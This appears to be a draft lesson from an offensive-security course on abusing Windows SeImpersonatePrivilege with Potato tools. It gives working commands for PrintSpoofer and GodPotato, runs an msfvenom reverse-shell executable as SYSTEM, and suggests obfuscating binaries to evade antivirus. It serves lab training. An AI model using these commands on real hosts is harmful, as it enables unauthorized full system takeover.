---
title: Token Privileges and Potato Attacks
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [06-windows-privesc/01-windows-enumeration]
tools: [printspoofer, godpotato, juicypotato, msfvenom]
lab-safe: yes
---

# Lesson 06.02 — Token Privileges and Potato Attacks

> After this lesson you can turn `SeImpersonatePrivilege` into a SYSTEM shell using the right Potato tool for the Windows version.

## 1. Concept

A Windows **token** carries your identity and privileges. **`SeImpersonatePrivilege`** lets a process impersonate the token of a client that connects to it. The **Potato** family tricks a SYSTEM service into authenticating to a listener you control, then impersonates that SYSTEM token — giving you a SYSTEM shell. Service accounts (IIS `apppool`, MSSQL, etc.) usually hold this privilege, which is why web/db footholds so often lead straight to SYSTEM.

Analogy: you can't walk into the vault, but you can impersonate anyone who hands you their badge. You trick the building manager (SYSTEM) into handing you theirs.

New terms (→ `GLOSSARY.md`): **access token**, **impersonation**, **PrintSpoofer**, **GodPotato**, **JuicyPotato**, **RoguePotato**.

## 2. Why it matters

- **Defender's view:** `SeImpersonate` on a service account is powerful by design (it's how services work) but means a service compromise = SYSTEM. Mitigate by patching and least-privilege service accounts.
- **Attacker's view:** the most reliable Windows privesc. If `whoami /priv` shows `SeImpersonate`/`SeAssignPrimaryToken` enabled, SYSTEM is usually minutes away.

## 3. Essential tools / commands

| Tool | When to use |
|---------|--------------|
| `whoami /priv` | Confirm `SeImpersonatePrivilege: Enabled` |
| `PrintSpoofer64.exe -i -c cmd` | Win10/Server 2016–2019+ (spooler trick) |
| `GodPotato -cmd "cmd /c whoami"` | Modern, works across many builds (needs .NET) |
| `JuicyPotato.exe ...` | Older (Win7/2008–2012R2, pre-patch) |
| `RoguePotato` | When JuicyPotato's CLSID path is patched |
| `msfvenom ... -f exe` | Build a payload the Potato runs |

## 4. Demonstration

**Confirm the privilege:**

```powershell
whoami /priv | findstr /i impersonate
```

```text
SeImpersonatePrivilege        Enabled
```

**PrintSpoofer (common on modern Windows):**

```powershell
.\PrintSpoofer64.exe -i -c "cmd.exe"
whoami
```

```text
nt authority\system
```

**GodPotato (version-agnostic, catch a reverse shell):** start a listener (Lesson 03.03), build a payload, then:

```powershell
.\GodPotato-NET4.exe -cmd "C:\temp\rev.exe"
```

```text
[*] CreateProcess: rev.exe
# your listener catches a SYSTEM shell
```

What to notice: pick the tool by Windows version — PrintSpoofer/GodPotato for modern builds, JuicyPotato for old unpatched ones. All require `SeImpersonate` or `SeAssignPrimaryToken` enabled. The `-c`/`-cmd` payload is anything from `cmd.exe` to a reverse-shell exe you built with msfvenom.

## 5. Hands-on practice

Target: *a lab Windows VM where your shell holds `SeImpersonate`.*

1. Confirm `SeImpersonatePrivilege: Enabled` with `whoami /priv`.
2. Transfer PrintSpoofer64.exe; run `-i -c cmd`; confirm `nt authority\system`.
3. Build a reverse-shell exe with msfvenom; host it.
4. Use GodPotato to execute it; catch a SYSTEM reverse shell.
5. Grab the proof file from `C:\Users\Administrator\Desktop\`.

## 6. Verification

- [ ] I confirmed the impersonation privilege.
- [ ] I got an interactive SYSTEM shell.
- [ ] I chose the Potato variant matching the OS version.
- [ ] I read the Administrator proof file.

## 7. Check yourself

1. What does `SeImpersonatePrivilege` allow?
2. Why do service accounts (IIS/MSSQL) so often have it?
3. How do you choose between PrintSpoofer, GodPotato, and JuicyPotato?
4. What's the general trick all Potatoes share?

(Answers at the bottom.)

## 8. Ethics and safety note

These give full SYSTEM control. Lab/authorized hosts only. Potato binaries are flagged by AV — only disable/bypass AV on machines you own for study. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save `whoami /priv`, the tool/version used, and SYSTEM proof to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add windows-privesc 06.02 (token potato)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| No SYSTEM | Wrong Potato for OS | Try PrintSpoofer→GodPotato→RoguePotato in turn |
| Blocked by AV | Signatured binary | Recompile/obfuscate; lab AV off; different variant |
| GodPotato errors | Wrong .NET build | Use the `-NET4`/`-NET35` matching the host |
| JuicyPotato fails | CLSID patched | Use RoguePotato/PrintSpoofer instead |

## Further reading

- itm4n PrintSpoofer writeup; GodPotato repo; HackTricks "SeImpersonate / Potato".

## Answers

1. Impersonating the security token of a client that connects to your process — effectively acting as that identity.
2. Services must impersonate clients to do work on their behalf, so Windows grants them that privilege by design.
3. By OS version/patch level: PrintSpoofer/GodPotato for modern builds, JuicyPotato for old unpatched (pre-2019) systems.
4. Coerce a SYSTEM service to authenticate to a listener you control, then impersonate the resulting SYSTEM token.
